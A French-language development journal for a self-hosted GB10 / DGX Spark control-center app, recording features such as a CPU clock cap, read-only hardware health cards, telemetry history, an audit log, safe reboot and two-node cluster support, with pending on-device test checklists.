partagent le même budget. Mesure du fil, GPU déjà à 1800 MHz : −10 à 15 W, pic 84–90 °C → ~70 °C, sans perte.

**Réglage** : clé `cpuBigCoreMaxMhz` (défaut affiché 3000 MHz, `null` = retour au max d'usine), appliquée par
`apply.py` en écrivant `scaling_max_freq` (kHz) des gros cœurs, puis en le relisant : l'action est `failed` si la
valeur relue dépasse la valeur demandée. Pas de dépendance à `cpupower` (écriture sysfs directe, comme
`cpupower frequency-set -u`).

**Précautions** :
- plancher 2808 MHz (max des A725) dans la liste blanche d'`apply.py`, la validation du backend et l'UI ;
- gros cœurs détectés par `cpuinfo_max_freq` > 2808 MHz plutôt que codés en dur (`cpu5-9,15-19` sur ce GB10) ;
  une valeur au-dessus du max d'usine est bornée au max ;
- `gb10-tuning.service` ordonné `After=nv-cpu-governor.service`, qui réécrit les fréquences au boot ;
- le backend relit `scaling_max_freq` et `scaling_cur_freq` de chaque gros cœur (via `/host/sys`) : badge
  `Diverged` si l'un dépasse le plafond (réécrit par `nv-cpu-governor` ou autre), à corriger par `Re-apply`.

**Correctif au passage** : le backend lisait `result.json` comme un objet indexé par clé (`actions[key].state`)
alors qu'`apply.py` écrit une liste `{key, status, detail}`. Les états `failed` et `skipped` n'étaient donc jamais
affichés ; ils le sont maintenant, pour toutes les cartes.

## ⏳ TEST EN ATTENTE — plafond CPU sur le GB10 (posé le 2026-11-13, non joué)

1. Réinstaller `apply.py` et `gb10-tuning.service` (commandes d'installation du README), puis `daemon-reload`.
2. ~~Vérifier ce que fait `nv-cpu-governor`~~ vérifié le 2026-11-13 (lecture seule) : oneshot `Type=idle` au boot qui
   ne lance que `cpupower frequency-set -g performance` ; il change le governor, pas `scaling_max_freq`. Gros cœurs
   confirmés `cpu5-9,15-19` à 3900 MHz, A725 à 2808 MHz, pilote `cppc_cpufreq`. Avec `Type=idle`, `After=` n'attend
   que son lancement, pas sa fin : sans conséquence ici puisqu'il ne touche pas au plafond, et la relecture le dirait.
3. Dans la carte « CPU clock cap (X925 cores) », `Apply` à 3000, puis
   `grep . /sys/devices/system/cpu/cpu{5..9}/cpufreq/scaling_max_freq /sys/devices/system/cpu/cpu1{5..9}/cpufreq/scaling_max_freq`
   (attendu 3000000) et `cat /etc/gb10-tuning/result.json`.
4. Sous une charge vLLM, comparer `scaling_cur_freq` des X925, la puissance et la température max avant/après.
5. Redémarrer et vérifier que le plafond est toujours en place après `nv-cpu-governor`.

## 2026-11-23 — Carte « Thermal & fans » en lecture seule (BIOS 5.0 / EC)

Origine : Lionel a installé le BIOS 5.36_5.0.0 (28/10/2026) sur la Dell Pro Max with GB10 et demande si
le contrôle thermique et la vitesse des ventilateurs sont désormais pilotables depuis l'app.

**Étude (sans rien modifier).** EC en `0x02000d00` (fwupd, aucune mise à jour proposée). Le firmware
expose deux ventilateurs ACPI `\_SB.FAN0` / `\_SB.FAN1` (`PNP0C0B`, pilote `acpi_fan`) : tr/min lisibles
via hwmon `fan1_input`, et un cooling device « Fan » de niveau 0–100 (`cur_state` écrivable par root).
Sept zones thermiques ACPI (`TSOC`, `TS0E`, `TS0P`, `TS1E`, `TS1P`, `TGPU`, `TUNC`), avec pour seule
consigne un arrêt critique à 104,8 °C et aucun ventilateur lié : c'est l'EC qui ventile, seul. Pas d'EC
ACPI (`PNP0C09`), pas de WMI, pas d'IPMI ; `nvidia-smi` ne voit ni ventilateurs ni limite de puissance.
Les pilotes communautaires (`dgx-spark-fan-control`, `dgx-spark-fan-override`) ne visent que la carte
FE P4242. Le libellé « cluster n · efficiency/performance » des zones `TSnE/TSnP` est déduit des noms,
non documenté.

**Livré.** `backend/thermal.js` (+ `thermal.test.js`) lit ventilateurs, zones et versions via
`/host/sys` (BIOS par DMI, EC et capsule UEFI par l'ESRT, lisible car le conteneur tourne en root) ;
route `GET /api/gb10/thermal` (mémo 2 s) ; `frontend/src/components/ThermalCard.tsx` affichée au-dessus
des réglages, rafraîchie toutes les 5 s, masquée si l'API échoue. Aucune écriture sur l'hôte.

**Premier test de pilotage (Lionel, 2026-11-23 10:17).** `echo 50 > cooling_device0/cur_state` :
les deux ventilateurs affichent ensuite le niveau 50, mais leurs tr/min ne bougent pas (~2020 / 2060).
Niveau 50 sans effet visible au repos : l'EC l'ignore, ou il agit comme plancher sous la demande
actuelle. À trancher avant tout réglage « plancher ventilateurs » dans `apply.py`.

## ✅ Test joué — effet de `cur_state` sur les ventilateurs (2026-11-23)

Lionel a écrit `50` puis `100` dans `cooling_device0/cur_state` (niveau tenu ~40 s à 100), puis `0`.
Aucune hausse de tr/min relevée par l'app, aucun bruit de ventilateur. Conclusion : avec le BIOS 5.0 et
l'EC `0x02000d00`, le niveau ACPI est accepté mais ignoré par l'EC ; pas de réglage « plancher
ventilateurs » dans `apply.py`. La carte reste en lecture seule. À retester à chaque nouvel EC.

## 2026-11-23 — Carte « Storage » en lecture seule (disque, technologie, espace libre)

Demande de Lionel : voir dans la page GB10 les infos du disque (modèle, technologie, capacité, espace
libre). Tout se lit sans `sudo` et sans nouveau montage :

- **Disques** : `/host/sys/block/<disque>` (loop, ram, zram, dm, md exclus). NVMe : modèle, série,
  firmware sous `device/`, lien PCIe sous `device/device/current_link_{speed,width}` (16 GT/s → Gen4),
  température « Composite » du hwmon du contrôleur. Autres disques : `queue/rotational` → SSD / HDD,
  interface déduite du chemin sysfs (USB, SATA, virtio, MMC).
- **Partitions** : points de montage et système de fichiers lus dans `/proc/1/mountinfo` (la table de
  montage de l'**hôte**, le conteneur étant en `pid: host`).
- **Espace libre** : `statfs` sur un bind mount du conteneur portant le même `major:minor` (ici
  `/etc/gb10-tuning` pour la racine). `/proc/1/root` est refusé (EACCES, pas de `CAP_SYS_PTRACE`). La
  partition EFI, non montée dans le conteneur, n'affiche que sa taille. Libre = `bavail` (le « Avail »
  de `df`).

Fichiers : `backend/storage.js` (+ `storage.test.js`, 5 tests), route `GET /api/gb10/storage` (mémo 5 s),
`frontend/src/components/StorageCard.tsx` sous la carte thermique, rafraîchie toutes les 30 s, masquée
si l'API échoue. Tailles en unités décimales (comme l'étiquette du disque), mention dans la carte.

**Vérifié sur le GB10 (promaxgb10)** : Micron 2500 2048 Go (`2500 Micron 2048GB`, firmware `25000102`),
NVMe SSD en PCIe Gen4 x4 (lien au maximum), 2,05 TB, ~42 °C ; `/` ext4 2,01 TB dont 1,27 TB libres
(identique à `df`), `/boot/efi` vfat 537 MB.

## 2026-12-11 — Santé SMART des NVMe dans la carte « Storage » (lot 1 MyDGX, point 1)

Origine : Lionel veut porter dans l'app les fonctionnalités de [MyDGX](https://github.com/yadox666/MyDGX)
(licence MIT). Tri présenté le 2026-12-11 ; Lionel a retenu le **lot 1 « machine et santé »** (pas la
couche d'inférence : profils, gateway, téléchargement de modèles). Premier point : la santé SMART du disque.

**Choix.** La page SMART exige root (ioctl d'administration sur `/dev/nvme0`) ; le conteneur reste non
privilégié. Même flux à sens unique que les mises à jour : `nvme-smart.timer` (boot + toutes les 15 min)
lance `nvme-smart.py`, qui lit `nvme smart-log -o json`, ou `smartctl --json=c -a` à défaut, normalise les
noms de champs (nvme-cli 1.x/2.x et smartctl diffèrent : `avail_spare` / `available_spare`,
`percent_used` / `percentage_used`, température en kelvins chez nvme-cli) et écrit
`/var/lib/spark-control-center/nvme-smart.json` de façon atomique (0644). Python plutôt que bash (MyDGX
concatène les sorties brutes) pour valider chaque sortie comme JSON. Le script n'accepte aucun argument et
l'app ne le déclenche jamais.

**Évaluation** (`backend/storage.js`, `assessHealth`) : critique si le disque lève un bit d'alerte critique
ou si la réserve passe sous son seuil ; avertissement si erreurs média, ≥ 80 % de l'endurance nominale
consommée, ou minutes au-delà de la température critique. Instantané de plus d'une heure = « stale ». Une
règle `nvme-health` dans `rules.js` remonte les disques non « ok » dans les Insights. Les « arrêts
brutaux » sont affichés tels quels : utile pour suivre les freezes du GB10.

Fichiers : `host/nvme-smart/{nvme-smart.py,test_nvme_smart.py,nvme-smart.service,nvme-smart.timer}`
(neufs, 4 tests avec faux `nvme`/`smartctl`), `backend/storage.js` (+ 5 tests), `rules.js`,
`insights.js`, `StorageCard.tsx` (bloc « Health (SMART) »), `types.ts`. Rendu vérifié dans Chromium avec
un faux `/sys` et un instantané factice.

## ⏳ TEST EN ATTENTE — santé SMART sur le GB10 (posé le 2026-12-11, non joué)

1. Installer le timer (commandes sous « Santé du stockage » du README) ; vérifier `command -v nvme`.
2. `sudo systemctl start nvme-smart.service && cat /var/lib/spark-control-center/nvme-smart.json`.
3. Comparer la carte « Storage » à `sudo nvme smart-log /dev/nvme0` (heures, cycles, arrêts brutaux, % utilisé).

## 2026-12-11 — Carte « Unified memory » et vidage du cache de pages (lot 1 MyDGX, point 2)

La PR #9 (santé SMART) est mergée le 2026-12-11. Point 2 du lot 1 repris de MyDGX : une carte mémoire
unifiée dans la page GB10.

**Lecture** (`backend/memory.js`, `GET /api/gb10/memory`, mémo 3 s) : `/proc/meminfo` découpe `MemTotal`
en processus CUDA (`nvidia-smi --query-compute-apps=pid,process_name,used_memory`, conteneur retrouvé par
le cgroup puis nommé via Docker), reste de l'usage (`MemTotal − MemAvailable − CUDA`), cache récupérable
(`MemAvailable − MemFree`) et libre. Les segments font toujours exactement `MemTotal` : `MemFree` est
plafonné à `MemAvailable`, et les segments CUDA sont mis à l'échelle si nvidia-smi annonce plus que
l'usage. Les allocations CUDA ne sont pas dans le `VmRSS` des processus (mémoire du pilote), d'où la
soustraction. Liste des 8 plus gros processus par `VmRSS` (`pid: host`).

**Vidage du cache de pages.** Pas un état désiré (rien à rejouer au boot), donc pas une clé de
`state.json` : l'app dépose `drop-caches.request` (un UUID aléatoire, rien d'autre ; 409 si une demande
attend déjà, sauf si elle traîne depuis plus de 2 min), la nouvelle unité `gb10-drop-caches.path`
(`PathExists=`) lance `gb10-apply.py --drop-caches`. `apply.py` supprime la demande **avant** tout (une
demande invalide ne relance pas l'unité en boucle), n'en recopie que l'id s'il respecte `[a-z0-9-]{1,64}`,
refuse un second vidage réel à moins de 30 s, puis `os.sync()` + `3` dans `/proc/sys/vm/drop_caches`, et
écrit `drop-caches.result` (MemFree avant / après). `GB10_DRY_RUN=1` respecté. Côté UI : bouton
« Drop page cache » avec confirmation, résultat du dernier vidage, avertissement si aucune unité hôte
ne prend la demande.

Fichiers : `backend/memory.js` (+ `memory.test.js`, 7 tests), `gb10.js` (2 routes),
`host/gb10-tuning/apply.py` (+ cas 13 de `test_apply.py`), `gb10-drop-caches.{path,service}` (neufs),
`frontend/src/components/MemoryCard.tsx` (entre les cartes thermique et stockage), `types.ts`. Rendu vérifié
dans Chromium avec un faux `/proc` et un faux `nvidia-smi` ; aller-retour demande → `apply.py
--drop-caches` en dry-run → résultat relu par l'API vérifié en local.

## ⏳ TEST EN ATTENTE — mémoire unifiée et vidage du cache sur le GB10 (posé le 2026-12-11, non joué)

1. Réinstaller `apply.py` et installer `gb10-drop-caches.{path,service}` (README, « Réglages GB10 »).
2. Vérifier que `nvidia-smi --query-compute-apps=pid,process_name,used_memory --format=csv` donne bien
   une mémoire par processus sur le GB10 (sinon les segments CUDA restent vides) et comparer la barre à
   `free -h`.
3. Cliquer « Drop page cache » : le cache récupérable doit chuter et « Last drop » afficher les Go libérés.

## 2026-12-11 — Préréglages du plafond GPU (lot 1 MyDGX, point 3)

La PR #10 (mémoire unifiée) est mergée le 2026-12-11. MyDGX n'offre que deux plafonds GPU fixes
(`gb10-clock-cap.sh` : 2200 MHz « balanced », 1800 MHz « efficient ») ; ici le plafond reste libre, et les
deux valeurs deviennent des boutons « Balanced · 2200 » / « Efficient · 1800 » sous le champ de la carte
« GPU clock cap ». Ils **remplissent seulement le champ** : l'application passe toujours par « Apply » et
le pipeline désiré / réel, donc rien n'est posé sans clic explicite. Le bouton correspondant à la valeur
saisie est mis en évidence. Une ligne ajoute la mesure du forum NVIDIA (1800 MHz = meilleure énergie par
token en décodage, limité par la bande passante mémoire). Frontend seul (`Gb10.tsx`), aucun fichier hôte.

## 2026-12-11 — Carte « Platform health » (lot 1 MyDGX, point 4)

La PR #11 (préréglages GPU) est mergée le 2026-12-11. Point 4 : un centre de santé inspiré de l'onglet
« Platform / Health Center » de MyDGX, en lecture seule, en tête de la page GB10.

**Deux sources.** Ce que le conteneur lit seul (`backend/health.js`, `GET /api/health`, mémo 10 s) : OS
et build DGX, noyau, `nvidia-smi` sans argument (versions pilote et CUDA, ou son message d'erreur),
`/host/sys/module/nvidia/version` (module réellement chargé), runtimes Docker. Ce qui demande root
(`journalctl -k`, `dkms`) ou des chemins de l'hôte (`/var/run/reboot-required`, `/usr/local/cuda`) passe
par un nouveau timer hôte à sens unique, `dgx-health.timer` (boot + 15 min) → `dgx-health.py` →
`/var/lib/spark-control-center/health.json`, sur le modèle de `nvme-smart`.

**Règles** (`buildChecks`, fonction pure) : critique si `nvidia-smi` échoue ou si un Xid matériel/firmware
apparaît (48, 63, 64, 74, 79, 92, 94, 95, 119, 120) ; avertissement si le module chargé est plus ancien que
le pilote installé (redémarrer), si le runtime Docker `nvidia` manque (avec la commande `nvidia-ctk`), Xid
applicatif, module DKMS pas « installed », redémarrage requis, unités systemd en échec, `dpkg --audit` non
vide. Sans timer, les lignes de l'hôte sont « unknown » avec l'indication d'installation. La règle Insights
`platform-health` reprend les lignes en avertissement ou critiques.

Fichiers : `host/dgx-health/{dgx-health.py,test_dgx_health.py,dgx-health.service,dgx-health.timer}`
(neufs, 3 tests avec faux outils), `backend/health.js` (+ `health.test.js`, 8 tests), `machine.js`
(exporte `getOsInfo` / `readDgxRelease`), `index.js`, `rules.js`, `insights.js`,
`frontend/src/components/HealthCard.tsx`, `Gb10.tsx`, `types.ts`. Rendu vérifié dans Chromium avec un
faux `nvidia-smi` et un instantané factice.

## ⏳ TEST EN ATTENTE — centre de santé sur le GB10 (posé le 2026-12-11, non joué)

1. Installer le timer (README, « Santé de la plateforme »), puis `sudo systemctl start dgx-health.service`
   et `cat /var/lib/spark-control-center/health.json`.
2. Vérifier que `journalctl -k --since -7d | grep Xid` et la ligne « Xid errors » concordent, et que
   `dkms status` correspond à la ligne DKMS (ou « dkms not installed » si les modules sont précompilés).
3. Vérifier que « Container GPU runtime » voit bien `nvidia` (`docker info | grep -i runtimes`).

## 2026-12-11 — Carte « Firmware » et versions installées (lot 1 MyDGX, point 5)

La PR #12 (centre de santé) est mergée le 2026-12-11. Point 5, inspiré de l'onglet « Updates » de MyDGX
(firmware, ConnectX-7, versions installées), en lecture seule, sous la carte des mises à jour apt.

- **ConnectX** : lu directement par le conteneur dans `/host/sys/class/infiniband/<mlx5_N>/{fw_ver,
  hca_type,board_id}` et `device/net/`. Les ports d'une même carte (même PSID et firmware) sont regroupés ;
  `MT4129` → ConnectX-7. Pas de recherche de mise à jour : NVIDIA livre ce firmware avec DGX OS.
- **fwupd** et **paquets** : ajoutés à `dgx-health.py`. `fwupdmgr get-devices --json` (appareils marqués
  `updatable`) et `get-updates --json --no-unreported-check --no-metadata-check` (métadonnées déjà en cache
  via `fwupd-refresh.timer`, aucun accès réseau, sortie non-JSON tolérée quand rien n'est en attente) ;
  `dpkg-query -W` filtré par une liste blanche de paquets clés (noyau nvidia, pilote, CUDA, Docker,
  containerd, toolkit, paquets DGX, fwupd, mlnx/doca), 60 au plus.
- Règle Insights `firmware-update-pending` (basse, haute si l'urgence fwupd est high/critical).

Fichiers : `backend/firmware.js` (+ `firmware.test.js`, 3 tests), `index.js`, `rules.js`, `insights.js`,
`host/dgx-health/dgx-health.py` (+ 2 tests), `frontend/src/components/FirmwareCard.tsx`, `Gb10.tsx`,
`types.ts`. Rendu vérifié dans Chromium avec un faux sysfs et un instantané factice.

## ⏳ TEST EN ATTENTE — firmware sur le GB10 (posé le 2026-12-11, non joué)

1. Réinstaller `dgx-health.py`, `sudo systemctl start dgx-health.service`.
2. Comparer la carte à `fwupdmgr get-devices` / `fwupdmgr get-updates` et à
   `cat /sys/class/infiniband/*/fw_ver` (le GB10 doit montrer une ConnectX-7).

## 2026-12-11 — Historique de télémétrie sur 7 jours (lot 1 MyDGX, point 6)

Point 6, d'après l'historique SQLite de MyDGX. Choix de Lionel (2026-12-11) : **fichiers JSONL dans un
volume**, pas de SQLite, l'image reste en Node 20. C'est le premier état écrit par l'app : un volume nommé
`scc-data` monté sur `/data` (`HISTORY_DIR=/data/history`), qui survit aux rebuilds.

- **Échantillonneur** (`backend/history.js`, démarré après `server.listen`, `HISTORY_DISABLED=1` pour
  l'arrêter) : une ligne par minute dans `telemetry-AAAA-MM-JJ.jsonl` (jour UTC). CPU (delta de
  `/proc/stat` sur la minute, pas l'instantané), mémoire et swap (`MemAvailable`), GPU (utilisation,
  température, puissance, horloge via `nvidia-smi`), zone thermique la plus chaude (`/host/sys/class/thermal`,
  l'alerte « ~90 °C sans log » du fil NVIDIA), débits réseau (`/proc/1/net/dev` de l'hôte, sans lo, veth,
  docker, br-, tailscale) et disque (`/proc/diskstats`, disques entiers). Le premier tick ne fait qu'amorcer
  les compteurs ; un compteur qui recule donne `null`, pas un débit négatif.
- **Rétention** : à chaque écriture, les fichiers de plus de 7 jours sont supprimés (~10 000 lignes,
  quelques Mo au plus).
- **API** `GET /api/history?range=1h|6h|24h|7d&end=<ms>` : fenêtre réduite à 360 seaux au plus, moyenne et
  max par seau, résumé moyenne / pic sur la fenêtre, `oldest` pour borner la navigation. Une ligne coupée
  par un arrêt brutal est ignorée.
- **UI** : carte « History » sous « Unified memory », six graphes (CPU+mémoire, GPU %, puissance,
  températures, réseau, disque), boutons ← / → et 1 h / 6 h / 24 h / 7 j ; rafraîchie chaque minute en mode
  direct.

Fichiers : `backend/history.js` (+ `history.test.js`, 5 tests), `index.js`, `docker-compose.yml` (volume
`scc-data`, `HISTORY_DIR`), `frontend/src/components/HistoryCard.tsx`, `Gb10.tsx`, `types.ts`. Rendu vérifié
dans Chromium sur 3 jours de données factices.

## ⏳ TEST EN ATTENTE — historique sur le GB10 (posé le 2026-12-11, non joué)

1. `git pull && docker compose up -d --build`, attendre 3 minutes : la carte « History » doit montrer des
   points ; `docker exec spark-control-center-app-1 ls /data/history`.
2. Rebuild de nouveau : l'historique doit survivre.
3. Vérifier que le débit réseau et la zone la plus chaude ont des valeurs plausibles sur le GB10.

## 2026-12-11 — Journal d'activité (lot 1 MyDGX, point 7)

La PR #13 (firmware + historique) est mergée le 2026-12-11. Point 7, d'après la piste d'audit de MyDGX.

- **Capture** (`backend/audit.js`) : un middleware monté juste après `express.json()` journalise chaque
  `POST/PUT/PATCH/DELETE` sous `/api`, sauf les `/preview`, une fois la réponse envoyée (`finish`) : action
  lisible (table de routes connues, sinon « MÉTHODE chemin »), cible, statut, durée, client
  (`X-Forwarded-For` derrière Tailscale Serve, sinon l'adresse du socket), message d'erreur si échec.
  Les ids de conteneur sont résolus en nom **avant** le handler, pour qu'une suppression garde le nom.
- **Ce qui est gardé** : liste blanche seulement. Valeurs scalaires du `PUT /api/gb10/state`, dépôt
  déployé sans identifiants (`https://user:token@` retiré), branche et nom, chemin de sauvegarde `.bak`,
  id de la demande de vidage. Jamais le corps tel quel : ni jeton de preview, ni variables d'environnement
  d'un déploiement, ni contenu de fichier (vérifié par un test).
- **Stockage** : `/data/audit/audit.jsonl` dans le volume `scc-data` ; au-delà de 1 Mo il devient
  `audit.1.jsonl` (une génération gardée). `GET /api/audit?limit=` lit les deux, du plus récent au plus ancien.
- **UI** : carte « Activity log » en bas de la page GB10 (8 lignes, « Show all »), point vert / rouge,
  détail ou erreur, requête complète au survol de l'heure.

Fichiers : `backend/audit.js` (+ `audit.test.js`, 3 tests), `index.js`,
`frontend/src/components/ActivityCard.tsx`, `Gb10.tsx`, `types.ts`. Vérifié en local : réglages, vidage
accepté puis refusé (409), action conteneur en échec, tous journalisés et affichés.

## 2026-12-11 — Espace disque et redémarrage propre (lot 1 MyDGX, point 8, fin du lot 1)

La PR #14 (journal d'activité) est mergée le 2026-12-11. Dernier point du lot 1, d'après `gb10-safe-reboot.sh`
et la vue disque de MyDGX. Décision de Lionel (2026-12-11) : un **bouton dans l'app, avec confirmation** ;
il accepte que toute personne qui ouvre l'app (sans authentification) puisse redémarrer la machine.

- **Espace disque** : `dgx-health.py` mesure une fois par heure (le résultat précédent est repris tant qu'il
  a moins d'une heure) avec `du -sx -B1` : `/var/lib/docker`, les dossiers de modèles connus (dans chaque
  home : `.cache/huggingface`, `.ollama`, `comfyui-spark/models`, `.cache/torch`, `.lmstudio/models` ; et
  `/usr/share/ollama/.ollama`, `/var/lib/ollama`), chaque `/home/<user>` **moins** ses modèles (pas de double
  compte), et « System and everything else » = utilisé (`statvfs`) − le reste. Sortie dans `health.json`
  (`diskUsage`). `dgx-health.service` passe en `Nice=19` + `IOSchedulingClass=idle`. Le backend l'ajoute à
  `GET /api/gb10/storage` (`usage`, validé, marqué ancien après 3 h) ; la carte Storage montre une barre et
  une liste (taille, % du disque, espace libre).
- **Redémarrage propre** : l'app dépose `/etc/gb10-tuning/reboot.request` (UUID seul ; l'API exige
  `{"confirm": "reboot"}`), `gb10-reboot.path` lance `gb10-apply.py --reboot` : la demande est supprimée
  d'abord, puis `nvidia-smi` est interrogé toutes les 5 s jusqu'à 3 mesures de suite ≤ 10 % et ≤ 60 °C
  (au plus 5 min, au-delà redémarrage quand même), puis `sync` + `systemctl reboot` (argv fixe).
  Avancement dans `reboot.result` (waiting / rebooting / cancelled / skipped / failed / done en dry-run) ;
  `reboot.cancel` annule pendant l'attente. Garde-fous : id `[a-z0-9-]{1,64}`, rien si la machine a démarré
  il y a moins de 5 min, une annulation laissée avant la demande est ignorée. Carte « Reboot » en bas de la
  page GB10 (bouton rouge + confirmation, Annuler pendant l'attente, état GPU en direct). Demandes et
  annulations sont dans le journal d'activité.

Fichiers : `host/dgx-health/{dgx-health.py,dgx-health.service,test_dgx_health.py}`,
`host/gb10-tuning/{apply.py,test_apply.py,gb10-reboot.path,gb10-reboot.service}` (neuves),
`backend/{storage.js,storage.test.js,reboot.js,reboot.test.js,gb10.js,audit.js}`,
`frontend/src/components/{StorageCard.tsx,RebootCard.tsx,Gb10.tsx}`, `types.ts`. Vérifié en local : tests
(node 116, apply.py cas 14, dgx-health 6/6), API (400 sans confirmation, 202, 409, annulation), dry-run de
`apply.py --reboot`, captures des deux cartes.

## ⏳ TEST EN ATTENTE — espace disque et redémarrage sur le GB10 (posé le 2026-12-11, non joué)

1. Réinstaller `dgx-health.py` + `dgx-health.service`, `apply.py`, installer `gb10-reboot.{path,service}`
   (README), `git pull && docker compose up -d --build`.
2. `sudo systemctl start dgx-health.service` (le premier `du` peut prendre quelques minutes) : la carte
   Storage doit montrer la répartition ; vérifier que les dossiers de modèles réels y sont.
3. Cliquer « Reboot the machine… » puis « Cancel » pendant l'attente avec un modèle chargé : la carte doit
   passer en « cancelled », sans redémarrage.
4. Recommencer GPU au repos : redémarrage en ~15 s, l'app revient seule. Vérifier si `nvidia-smi` donne une
   utilisation et une température numériques sur le GB10 (sinon l'attente ne se fait que sur ce qui est lu).

## 2026-12-31 — Prise en charge d'un cluster de deux GB10

Demande de Lionel : « j'ai mis mes 2 GB10 en cluster, il faudrait que ce soit pris en charge ». Lecture
retenue : voir les deux machines, leur lien et les modèles répartis depuis l'app. État réel relevé en lecture
seule sur les deux machines avant de finir le code (valeurs dans `docs/HANDOVER.md`, section 5).

- **Page « Cluster »** : les deux machines côte à côte, le lien ConnectX, les modèles répartis, les écarts de
  versions et de réglages. Visible seulement si un câble est branché ou si l'app est jumelée.
- **Relais `peer`** : l'app n'a pas d'authentification et tient `docker.sock`, donc elle reste sur `127.0.0.1`.
  Un conteneur séparé, sans montage ni privilège, écoute sur l'adresse du câble, exige un jeton et ne sait
  relire qu'une URL locale. Écartés : publier l'app sur le lien (accès root à la voisine), une clé SSH montée
  dans le conteneur (même portée), un `ports:` lié à l'adresse du câble (conteneur bloqué câble débranché).
- **Moteurs** : reconnus par leurs processus ; seuls le moteur, le modèle et les options de répartition sont
  extraits, jamais la ligne de commande.
- **Réponse de la voisine** : reconstruite champ par champ, bornée à 256 Kio et 5 s.
- **Insights** : règle `cluster-health` (voisine injoignable, lien dégradé, écarts).
- Corrigé au passage : le titre de l'en-tête était invisible sur toutes les pages, comme celui des fenêtres de confirmation et de déploiement (`text-base` prend ici la
  couleur de fond `base`, pas la taille de police).

Vérifié avec deux apps et deux relais simulés sur un même poste, aux valeurs relevées (adresses, MTU, compteurs
à 0) : page, non-appairage, voisine coupée, jeton refusé, adresse absente au démarrage. Non vérifié : les
conteneurs eux-mêmes et le trafic RDMA réel.

**Essai réel le 2026-12-31** (choix de Lionel : essayer avant de fusionner), branche installée sur les deux
GB10 : chaque machine voit l'autre, 10 contrôles sur 10 ok, relais lié à l'adresse du câble seulement, 401 sans
jeton, voisine arrêtée signalée puis retrouvée en quelques secondes. Deux défauts corrigés ensuite :

- « nvidia runtime missing » à tort sur les deux machines : ces GB10 donnent le GPU aux conteneurs par CDI, sans
  runtime `nvidia`. `health.js` accepte maintenant le runtime, un périphérique CDI, ou le GPU vu depuis l'app.
- Modèle affiché « model » (chemin `/model` du conteneur) : `--served-model-name` / `--alias` est préféré.

## ⏳ TEST EN ATTENTE — cluster, le reste (posé le 2026-12-31 ; points 1 à 3 joués, 4 et 5 non joués)

1. Sur les deux machines : `git pull`, `.env` (README, « Cluster »), `docker compose up -d --build`.
2. Page Cluster : les deux machines présentes, lien à 200 Gb/s sur les deux interfaces, aucun écart inattendu.
3. `docker compose stop peer` sur l'une : l'autre doit l'annoncer injoignable, puis la retrouver.
4. Lancer un modèle réparti : il doit apparaître sur les deux machines, et la colonne RDMA doit bouger.
5. Redémarrer une machine câble branché : son relais doit revenir seul.

## 2027-01-01 — Redémarrer et éteindre chaque machine depuis la page Cluster

Demande de Lionel : deux boutons sur chaque nœud pour éteindre et redémarrer.

- **Boutons** « Reboot » et « Shut down » sur chaque carte. La confirmation nomme la machine, les modèles qui
  seront arrêtés et, pour une extinction, rappelle qu'il faut appuyer sur le bouton de la machine pour la
  rallumer. « Cancel » pendant l'attente du GPU.
- **Hôte** : l'extinction suit le même déroulement que le redémarrage propre, avec des fichiers et une unité à
  part (`gb10-poweroff.*`). Écarté : un champ « action » dans `reboot.request`, qu'un `apply.py` plus ancien
  aurait ignoré en redémarrant la machine.
- **Relais** : accepte trois actions fixes en plus de l'état, toujours avec le jeton. L'app n'accepte que les
  machines de `CLUSTER_PEERS`, et l'API exige l'action répétée dans `confirm`.
- Demandes et annulations figurent dans le journal d'activité des deux machines.

Vérifié en simulation : extinction demandée à la voisine (et à elle seule) puis annulée, redémarrage local,
machine inconnue et confirmation absente refusées. Aucune machine réelle n'a été éteinte ni redémarrée.

## ⏳ TEST EN ATTENTE — alimentation (posé le 2027-01-01, non joué)

1. Sur les deux machines : mettre à jour l'app, puis réinstaller `apply.py` et les unités (README, « Réglages GB10 »).
2. Depuis `promaxgb10-95c7`, « Reboot » sur `gb10-demo` puis « Cancel » : rien ne doit redémarrer.
3. Recommencer sans annuler : `gb10-demo` devient injoignable, puis revient seule avec son relais.
4. « Shut down » sur `gb10-demo`, puis la rallumer à la main.
